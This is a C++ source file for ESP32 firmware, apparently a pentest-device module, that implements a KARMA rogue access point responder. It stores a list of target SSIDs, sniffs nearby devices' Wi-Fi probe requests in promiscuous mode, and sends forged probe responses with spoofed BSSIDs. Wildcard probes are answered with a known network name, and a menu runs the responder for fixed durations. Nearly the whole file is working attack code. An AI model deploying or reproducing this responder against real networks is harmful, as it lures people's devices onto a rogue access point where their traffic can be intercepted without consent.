#include "bbh_karma.h"

#include <Arduino.h>
#include <ArduinoJson.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <globals.h>
#include <map>

#include "core/display.h"
#include "core/sd_functions.h"
#include "modules/bbh/bbh_journal.h"
#include "modules/wifi/wifi_atks.h"

// Owned by wifi_atks.cpp (not header-declared).
extern bool wifi_atk_setWifi();
extern bool wifi_atk_unsetWifi();

#define KARMA_KNOWN_JSON "/karma_known.json"
#define KARMA_MAX 32

static std::vector<String> g_known;
static bool g_loaded = false;

static void loadInternal() {
    g_known.clear();
    FS *fs = nullptr;
    if (!getFsStorage(fs)) { g_loaded = true; return; }
    File f = fs->open(KARMA_KNOWN_JSON);
    if (!f) { g_loaded = true; return; }
    JsonDocument doc;
    if (deserializeJson(doc, f)) { f.close(); g_loaded = true; return; }
    f.close();
    const JsonArray arr = doc["known"].as<JsonArray>();
    for (JsonVariant v : arr) {
        const String s = v.as<String>();
        if (s.length() && g_known.size() < KARMA_MAX) g_known.push_back(s);
    }
    g_loaded = true;
}

bool bbhKarma::load() {
    loadInternal();
    return !g_known.empty();
}

bool bbhKarma::save() {
    FS *fs = nullptr;
    if (!getFsStorage(fs)) return false;
    File f = fs->open(KARMA_KNOWN_JSON, "w");
    if (!f) return false;
    JsonDocument doc;
    JsonArray arr = doc.to<JsonArray>();
    for (const String &s : g_known) arr.add(s);
    serializeJson(doc, f);
    f.close();
    return true;
}

const std::vector<String> &bbhKarma::known() {
    if (!g_loaded) loadInternal(); // lazy load once
    return g_known;
}

bool bbhKarma::isKnown(const String &ssid) {
    if (!ssid.length()) return false;
    for (const String &s : known()) {
        if (s.equalsIgnoreCase(ssid)) return true;
    }
    return false;
}

bool bbhKarma::add(const String &ssid) {
    if (!ssid.length()) return false;
    loadInternal();
    if (isKnown(ssid)) return false;
    if (g_known.size() >= KARMA_MAX) return false;
    g_known.push_back(ssid);
    const bool ok = save();
    if (ok) {
        Serial.printf("KARMA known add %s (%u total)\n", ssid.c_str(), (unsigned)g_known.size());
    }
    return ok;
}

bool bbhKarma::remove(const String &ssid) {
    loadInternal();
    for (auto it = g_known.begin(); it != g_known.end(); ++it) {
        if (it->equalsIgnoreCase(ssid)) {
            g_known.erase(it);
            const bool ok = save();
            if (ok) Serial.printf("KARMA known del %s (%u left)\n", ssid.c_str(), (unsigned)g_known.size());
            return ok;
        }
    }
    return false;
}

void bbhKarma::clear() {
    g_known.clear();
    save();
    Serial.println("KARMA known cleared");
}

/*********************
**  P2 wave 1 — auto-responder (certkiller style)
 *********************/
namespace {

struct KarmaProbeHit {
    uint8_t mac[6];
    char ssid[33];
    int8_t rssi;
};

constexpr size_t KARMA_HIT_RING = 16;
KarmaProbeHit g_hits[KARMA_HIT_RING];
volatile uint32_t g_hitHead = 0; // producer index (promisc rx cb)
volatile uint32_t g_hitTail = 0; // consumer index (main loop)

uint8_t g_respBssid[6] = {0};
uint32_t g_respTotal = 0;
std::map<String, uint32_t> g_lastResp; // "mac|ssid" -> last respond ms

const uint8_t KARMA_RATES[] = {0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24};

// Probe request -> ring. Keep the cb lean (parsing only, no TX).
void karmaProbeRx(void *buf, wifi_promiscuous_pkt_type_t type) {
    (void)type;
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    const uint16_t sigLen = pkt->rx_ctrl.sig_len;
    if (sigLen < 26) return;
    const uint16_t fc = (uint16_t)(f[0] | ((uint16_t)f[1] << 8));
    if (((fc >> 2) & 0x3) != 0) return;   // management only
    if (((fc >> 4) & 0xF) != 0x4) return; // probe request
    const uint8_t toDS = (fc >> 1) & 0x1;
    const uint8_t fromDS = (fc >> 3) & 0x1;
    const int off = 24 + ((toDS && fromDS) ? 6 : 0);
    if (off + 1 >= (int)sigLen) return;
    KarmaProbeHit hit;
    memcpy(hit.mac, f + 10, 6); // addr2 = source
    hit.rssi = pkt->rx_ctrl.rssi;
    const uint8_t tag = f[off];
    const uint8_t len = f[off + 1];
    if (tag == 0 && len <= 32 && off + 2 + len <= (int)sigLen) {
        memcpy(hit.ssid, f + off + 2, len);
        hit.ssid[len] = '\0';
    } else {
        hit.ssid[0] = '\0'; // wildcard probe
    }
    const uint32_t next = (g_hitHead + 1) % KARMA_HIT_RING;
    if (next != g_hitTail) { // full -> drop (consumer catches up)
        g_hits[g_hitHead] = hit;
        g_hitHead = next;
    }
}

// Probe response — same frame layout as karma_attack.cpp sendProbeResponse
// (seq, timestamp=0, beacon interval 100 TU, capability, SSID + rates + DS tags).
void sendKarmaProbeResp(const String &ssid, const uint8_t *dstMac, uint8_t channel) {
    uint8_t fr[128] = {0};
    size_t pos = 0;
    fr[pos++] = 0x50; fr[pos++] = 0x00; fr[pos++] = 0x00; fr[pos++] = 0x00;
    memcpy(&fr[pos], dstMac, 6); pos += 6;
    memcpy(&fr[pos], g_respBssid, 6); pos += 6;
    memcpy(&fr[pos], g_respBssid, 6); pos += 6;
    fr[pos++] = 0x00; fr[pos++] = 0x00;             // seq
    for (int i = 0; i < 8; i++) fr[pos++] = 0x00;   // timestamp
    fr[pos++] = 0x64; fr[pos++] = 0x00;             // beacon interval 100 TU
    fr[pos++] = 0x01; fr[pos++] = 0x04;             // capability
    fr[pos++] = 0x00; fr[pos++] = ssid.length();    // SSID tag
    memcpy(&fr[pos], ssid.c_str(), ssid.length()); pos += ssid.length();
    fr[pos++] = 0x01; fr[pos++] = sizeof(KARMA_RATES);
    memcpy(&fr[pos], KARMA_RATES, sizeof(KARMA_RATES)); pos += sizeof(KARMA_RATES);
    fr[pos++] = 0x03; fr[pos++] = 0x01; fr[pos++] = channel; // DS param
    send_raw_frame(fr, (int)pos);
}

String karmaMacToStr(const uint8_t *m) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             m[0], m[1], m[2], m[3], m[4], m[5]);
    return String(buf);
}

} // namespace

uint32_t bbhKarma::respondTotal() {
    return g_respTotal;
}

void bbhKarma::autoRespond(uint32_t durationMs, int preferCh) {
    if (durationMs == 0) durationMs = 60000;
    const std::vector<String> &k = known();
    if (k.empty()) {
        Serial.println("KARMA resp: known list empty — 'karma add <ssid>' dulu");
        return;
    }
    wifi_atk_setWifi();

    // ---- Channel: preferCh, else strongest known AP, else strongest any, else 1
    int ch = (preferCh >= 1 && preferCh <= 14) ? preferCh : 0;
    if (!ch) {
        int bestKnownCh = 0, bestAnyCh = 0;
        int8_t bestKnownRssi = -128, bestAnyRssi = -128;
        const int n = WiFi.scanNetworks(false, false);
        for (int i = 0; i < n; i++) {
            const String s = WiFi.SSID(i);
            const int r = WiFi.RSSI(i);
            const uint8_t c = (uint8_t)WiFi.channel(i);
            if (r > bestAnyRssi) { bestAnyRssi = r; bestAnyCh = c; }
            if (isKnown(s) && r > bestKnownRssi) { bestKnownRssi = r; bestKnownCh = c; }
        }
        WiFi.scanDelete();
        ch = bestKnownCh ? bestKnownCh : (bestAnyCh ? bestAnyCh : 1);
    }

    // ---- BSSID: softAP's, fallback locally-administered random
    const String apMacStr = WiFi.softAPmacAddress();
    unsigned int mb[6] = {0};
    if (sscanf(apMacStr.c_str(), "%02x:%02x:%02x:%02x:%02x:%02x",
               &mb[0], &mb[1], &mb[2], &mb[3], &mb[4], &mb[5]) == 6) {
        for (int i = 0; i < 6; i++) g_respBssid[i] = (uint8_t)mb[i];
    }
    bool zeroBssid = true;
    for (int i = 0; i < 6; i++) zeroBssid = zeroBssid && (g_respBssid[i] == 0);
    if (zeroBssid) {
        for (int i = 0; i < 6; i++) g_respBssid[i] = (uint8_t)(esp_random() & 0xFF);
        g_respBssid[0] = (g_respBssid[0] & 0xFE) | 0x02;
    }

    esp_wifi_set_channel((uint8_t)ch, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_promiscuous(true);
    wifi_promiscuous_filter_t filt = {};
    filt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(karmaProbeRx);

    g_hitHead = 0;
    g_hitTail = 0;
    g_respTotal = 0;
    g_lastResp.clear();

    Serial.printf("KARMA resp start ch=%d known=%u durationMs=%lu\n",
                  ch, (unsigned)k.size(), (unsigned long)durationMs);
    bbhJournal::log("karma.respond",
                    "ch=" + String(ch) + " known=" + String((unsigned)k.size()) +
                        " durationMs=" + String((unsigned)durationMs));

    const uint32_t t0 = millis();
    uint32_t lastFeed = 0;
    while ((uint32_t)(millis() - t0) < durationMs) {
        if (check(EscPress)) break;
        while (g_hitTail != g_hitHead) {
            const KarmaProbeHit hit = g_hits[g_hitTail];
            g_hitTail = (g_hitTail + 1) % KARMA_HIT_RING;
            const String ssid(hit.ssid);
            // Wildcard probe -> first known SSID (certkiller style).
            const String target = ssid.length() ? ssid : String(k[0]);
            const String mac = karmaMacToStr(hit.mac);
            const String key = mac + "|" + target;
            const uint32_t now = millis();
            auto it = g_lastResp.find(key);
            if (it != g_lastResp.end() && now - it->second < 800) continue;
            if (g_lastResp.size() >= 64) g_lastResp.clear();
            g_lastResp[key] = now;
            sendKarmaProbeResp(target, hit.mac, (uint8_t)ch);
            g_respTotal++;
            if (g_respTotal == 1 || now - lastFeed >= 500) {
                lastFeed = now;
                Serial.printf("KARMA resp\t%s\t%s\t%d\t%lu\n",
                              target.c_str(), mac.c_str(), (int)hit.rssi,
                              (unsigned long)g_respTotal);
            }
        }
        vTaskDelay(pdMS_TO_TICKS(20));
    }

    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(nullptr);
    Serial.printf("KARMA resp done total=%lu elapsedMs=%lu\n",
                  (unsigned long)g_respTotal, (unsigned long)(millis() - t0));
    bbhJournal::log("karma.respond.done",
                    "total=" + String((unsigned)g_respTotal) +
                        " elapsedMs=" + String((unsigned)(millis() - t0)));
    returnToMenu = true;
}

void bbhKarma::responderMenu() {
    while (true) {
        std::vector<Option> localOptions = {
            {"30 seconds", []() { autoRespond(30000); }},
            {"1 minute",  []() { autoRespond(60000); }},
            {"5 minutes", []() { autoRespond(300000); }},
            {"10 minutes", []() { autoRespond(600000); }},
            {"Back",      []() {}},
        };
        int selected = loopOptions(localOptions, MENU_TYPE_SUBMENU, "Karma Responder");
        if (selected == -1 || selected == (int)localOptions.size() - 1) return;
    }
}
